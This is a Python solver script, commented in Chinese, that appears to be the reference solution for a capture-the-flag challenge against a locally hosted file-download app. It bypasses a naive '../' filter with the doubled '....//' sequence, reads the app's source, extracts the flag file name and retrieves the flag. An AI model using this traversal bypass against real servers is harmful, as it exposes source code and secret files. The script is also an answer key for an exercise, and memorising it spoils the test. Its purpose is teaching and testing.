# -*- coding: utf-8 -*-
"""Acme 档案中心 —— 参考解法（路径穿越 + 源码审计）。

用法:  python solve.py [base_url]      # 默认 http://127.0.0.1:5000
"""
import re
import sys
import urllib.parse
import urllib.request

BASE = sys.argv[1] if len(sys.argv) > 1 else "http://127.0.0.1:5000"


def fetch(path):
    url = BASE.rstrip("/") + path
    try:
        with urllib.request.urlopen(url, timeout=15) as r:
            return r.status, r.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")


def get_file(name):
    """name 是想要的文件路径（相对 instance/）。"""
    q = urllib.parse.quote(name, safe="")
    return fetch("/download?file=" + q)


def extract_pre(html):
    m = re.search(r"<pre>(.*?)</pre>", html, re.S)
    if not m:
        return None
    import html as H
    return H.unescape(m.group(1))


def main():
    print("[1] 正常下载公开档案")
    st, body = get_file("public/readme.txt")
    print("    http", st, "->", (extract_pre(body) or "").strip()[:60])

    print("[2] 朴素过滤：直接 ../ 会被删掉")
    st, body = get_file("../app.py")
    m = re.search(r"清洗后：<code>(.*?)</code>", body)
    print("    http", st, "清洗后 =", m.group(1) if m else "?", "  (../ 被吞了)")

    print("[3] 双写绕过：....//  删一次之后又变回 ../")
    st, body = get_file("....//app.py")
    src = extract_pre(body)
    print("    http", st, "源码长度 =", len(src or ""))
    if not src:
        print("    失败，停止")
        return 1

    print("[4] 源码里找到 flag 文件名")
    m = re.search(r'FLAG_FILE\s*=\s*"([^"]+)"', src)
    if not m:
        print("    没找到 FLAG_FILE")
        return 1
    flag_rel = m.group(1)
    print("    FLAG_FILE =", flag_rel)

    print("[5] 直接读它")
    st, body = get_file(flag_rel)
    flag = (extract_pre(body) or "").strip()
    print("    http", st, "->", flag)
    print()
    print("FLAG:", flag)
    return 0


if __name__ == "__main__":
    sys.exit(main())
